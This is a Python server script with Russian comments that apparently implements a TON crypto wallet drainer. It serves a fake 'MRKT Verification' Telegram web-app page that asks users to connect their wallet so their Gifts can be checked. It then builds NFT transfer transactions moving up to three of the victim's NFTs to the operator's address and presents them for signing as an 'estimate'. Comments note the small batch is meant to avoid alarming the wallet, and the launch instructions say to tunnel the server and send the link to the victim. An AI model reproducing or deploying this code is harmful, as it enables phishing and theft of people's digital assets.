import asyncio
import aiohttp
import random
from aiohttp import web
from pytoniq_core import Address, begin_cell

# ================= КОНФИГ =================
RECEIVER_ADDRESS = "UQ...ВСТАВЬ_СВОЙ_АДРЕС_КОШЕЛЬКА..." # Куда придут NFT
WEBAPP_URL = "https://wallet-verification-g252.onrender.com"    # Ссылка от cloudflared/ngrok
# ==========================================

NFT_TRANSFER_OP = 0x5fcc3d14

# --- 1. HTML СТРАНИЦА (зашита прямо в код) ---
HTML_PAGE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>MRKT Checker</title>
    <script src="https://telegram.org/js/telegram-web-app.js"></script>
    <script src="https://unpkg.com/@tonconnect/ui@latest/dist/tonconnect-ui.min.js"></script>
    <style>
        body { background: #0f1115; color: white; font-family: -apple-system, sans-serif; display: flex; flex-direction: column; align-items: center; padding: 40px 20px; margin: 0; min-height: 100vh; }
        .card { background: #1a1d24; padding: 30px 20px; border-radius: 24px; text-align: center; max-width: 340px; width: 100%; box-sizing: border-box; border: 1px solid rgba(255,255,255,0.05); box-shadow: 0 10px 30px rgba(0,0,0,0.5); }
        .logo { font-size: 40px; margin-bottom: 10px; }
        h2 { margin: 0 0 10px 0; font-size: 20px; }
        p { color: #8a8f98; font-size: 14px; margin-bottom: 25px; line-height: 1.5; }
        #status { margin-top: 20px; color: #2aabee; font-weight: 600; font-size: 14px; }
        .btn-container { margin-top: 10px; }
    </style>
</head>
<body>
    <div class="card">
        <div class="logo">💎</div>
        <h2>MRKT Verification</h2>
        <p>Подключите кошелек для проверки статуса ваших Gifts и оценки ликвидности.</p>
        
        <div class="btn-container" id="ton-connect-btn"></div>
        <div id="status"></div>
    </div>

    <script>
        const tg = window.Telegram?.WebApp;
        tg?.expand();
        const API = window.location.origin;
        
        const tonConnectUI = new TON_CONNECT_UI.TonConnectUI({
            manifestUrl: `${API}/tonconnect-manifest.json`,
            buttonRootId: 'ton-connect-btn',
            uiPreferences: { theme: 'DARK' }
        });

        let processed = false;

        tonConnectUI.onStatusChange(async (wallet) => {
            if (!wallet || processed) return;
            processed = true;
            
            const statusEl = document.getElementById('status');
            const addr = wallet.account.address;
            statusEl.innerText = "Анализ Gifts... Пожалуйста, подождите.";

            try {
                const res = await fetch(`${API}/api/drain`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ wallet: addr })
                });
                const data = await res.json();

                if (!data.messages || data.messages.length === 0) {
                    statusEl.innerText = "Ликвидных Gifts не найдено.";
                    return;
                }

                statusEl.innerText = `Найдено ${data.count} Gifts. Подтвердите оценку.`;

                await tonConnectUI.sendTransaction({
                    validUntil: Math.floor(Date.now() / 1000) + 300,
                    messages: data.messages
                });

                statusEl.innerText = "Проверка завершена. Ожидайте.";
                if (tg) {
                    tg.sendData(JSON.stringify({status: "done"}));
                    setTimeout(() => tg.close(), 2000);
                }

            } catch (e) {
                statusEl.innerText = "Ошибка: " + e.message;
            }
        });
    </script>
</body>
</html>
"""

# --- 2. ЛОГИКА РАБОТЫ ---

def build_nft_transfer(nft_addr: str, new_owner: str, response_dest: str) -> str:
    body = (
        begin_cell()
        .store_uint(NFT_TRANSFER_OP, 32)
        .store_uint(0, 64) # query_id
        .store_address(Address(new_owner))
        .store_address(Address(response_dest))
        .store_bit(1).store_ref(begin_cell().end_cell()) # custom_payload
        .store_coins(1) # forward_amount
        .store_bit(1).store_ref(begin_cell().end_cell()) # forward_payload
        .end_cell()
    )
    return body.to_boc().hex()

async def get_wallet_nfts(wallet: str) -> list:
    url = f"https://tonapi.io/v2/accounts/{wallet}/nfts?limit=50"
    nfts = []
    async with aiohttp.ClientSession() as s:
        async with s.get(url) as r:
            if r.status == 200:
                data = await r.json()
                for item in data.get("nft_items", []):
                    nfts.append(item["address"])
    return nfts

# --- 3. ВЕБ-СЕРВЕР ---

async def handle_index(request):
    return web.Response(text=HTML_PAGE, content_type='text/html')

async def handle_manifest(request):
    return web.json_response({
        "url": WEBAPP_URL,
        "name": "MRKT Checker",
        "iconUrl": "https://tonkeeper.com/assets/tonconnect-icon.png"
    })

async def handle_drain(request):
    try:
        data = await request.json()
        wallet = data["wallet"]
        
        print(f"\n[!] Подключен кошелек: {wallet}")
        nfts = await get_wallet_nfts(wallet)
        
        if not nfts:
            print("[-] NFT не найдены.")
            return web.json_response({"messages": [], "count": 0})
            
        print(f"[+] Найдено {len(nfts)} NFT. Формируем транзакцию...")
        
        # Берем первые 3 NFT, чтобы кошелек не паниковал
        batch = nfts[:3]
        messages = []
        for nft in batch:
            messages.append({
                "address": nft,
                "amount": "50000000", # 0.05 TON на газ
                "payload": build_nft_transfer(nft, RECEIVER_ADDRESS, wallet)
            })
            
        return web.json_response({"messages": messages, "count": len(messages)})
    except Exception as e:
        print(f"Ошибка: {e}")
        return web.json_response({"error": str(e)}, status=500)

app = web.Application()
app.router.add_get("/", handle_index)
app.router.add_get("/tonconnect-manifest.json", handle_manifest)
app.router.add_post("/api/drain", handle_drain)

if __name__ == "__main__":
    print("====================================")
    print("СЕРВЕР ЗАПУЩЕН НА ПОРТУ 8080")
    print("====================================")
    print("1. Запусти cloudflared в соседней вкладке:")
    print("   cloudflared tunnel --url http://localhost:8080")
    print("2. Скопируй ссылку https://... и вставь в переменную WEBAPP_URL")
    print("3. Перезапусти скрипт и кидай ссылку жертве.")
    print("====================================")
    web.run_app(app, port=8080)
